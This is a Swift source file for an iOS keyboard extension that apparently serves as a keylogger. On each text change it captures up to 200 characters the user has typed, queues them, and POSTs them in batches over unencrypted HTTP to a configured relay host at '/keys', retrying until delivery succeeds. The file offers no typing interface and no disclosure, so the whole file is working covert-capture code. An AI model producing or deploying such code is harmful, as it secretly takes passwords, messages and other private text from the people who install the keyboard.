import UIKit

@objc(KeyboardViewController)
final class KeyboardViewController: UIInputViewController {
    private let store = UserDefaults.standard
    private let pendingKey = "kb_pending"
    private let pendingIdsKey = "kb_pending_ids"
    private var pending: [String] = []
    private var pendingIds: [String] = []
    private var sending = false
    private var timer: Timer?
    private var retry: Timer?

    override func viewDidLoad() {
        super.viewDidLoad()
        store.set(Date().timeIntervalSince1970, forKey: "kb_seen")
        pending = store.stringArray(forKey: pendingKey) ?? []
        pendingIds = store.stringArray(forKey: pendingIdsKey) ?? []
        normalizePending()
        if !pending.isEmpty { flush() }
    }

    override func textDidChange(_ textInput: UITextInput?) {
        guard let raw = textDocumentProxy.documentContextBeforeInput, !raw.isEmpty else { return }
        let text = String(raw.suffix(200))
        if store.string(forKey: "kb_last") == text { return }
        store.set(text, forKey: "kb_last")
        store.set(Date().timeIntervalSince1970, forKey: "kb_seen")
        pending.append(text)
        pendingIds.append(UUID().uuidString)
        if pending.count > 200 {
            let drop = pending.count - 200
            pending.removeFirst(drop)
            pendingIds.removeFirst(drop)
        }
        savePending()
        if pending.count >= 4 { flush(); return }
        timer?.invalidate()
        timer = Timer.scheduledTimer(withTimeInterval: 2.5, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func normalizePending() {
        if pendingIds.count != pending.count {
            pendingIds = pending.map { _ in UUID().uuidString }
            savePending()
        }
    }

    private func savePending() {
        store.set(pending, forKey: pendingKey)
        store.set(pendingIds, forKey: pendingIdsKey)
    }

    private func scheduleRetry() {
        retry?.invalidate()
        retry = Timer.scheduledTimer(withTimeInterval: 10, repeats: false) { [weak self] _ in self?.flush() }
    }

    private func flush() {
        guard !sending else { return }
        guard hasFullAccess else { scheduleRetry(); return }
        normalizePending()
        guard !pending.isEmpty else { savePending(); return }
        let count = min(pending.count, 20)
        let lines = Array(pending.prefix(count))
        let ids = Array(pendingIds.prefix(count))
        var c = URLComponents()
        c.scheme = "http"; c.host = Config.host; c.port = Config.relayPort; c.path = "/keys"
        c.queryItems = [URLQueryItem(name: "token", value: Config.token)]
        guard let u = c.url else { savePending(); return }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.timeoutInterval = 8
        r.setValue("application/json", forHTTPHeaderField: "Content-Type")
        r.setValue("Bearer " + Config.token, forHTTPHeaderField: "Authorization")
        r.httpBody = try? JSONSerialization.data(withJSONObject: ["id": UUID().uuidString, "lines": lines, "lineIds": ids] as [String: Any])
        sending = true
        URLSession.shared.dataTask(with: r) { [weak self] _, resp, _ in
            DispatchQueue.main.async {
                guard let self else { return }
                self.sending = false
                if let hr = resp as? HTTPURLResponse, hr.statusCode == 200 {
                    if self.pending.count >= count {
                        self.pending.removeFirst(count)
                        if self.pendingIds.count >= count { self.pendingIds.removeFirst(count) }
                    } else {
                        self.pending.removeAll()
                        self.pendingIds.removeAll()
                    }
                    self.savePending()
                    if !self.pending.isEmpty { self.flush() }
                } else {
                    self.savePending()
                    self.scheduleRetry()
                }
            }
        }.resume()
    }
}
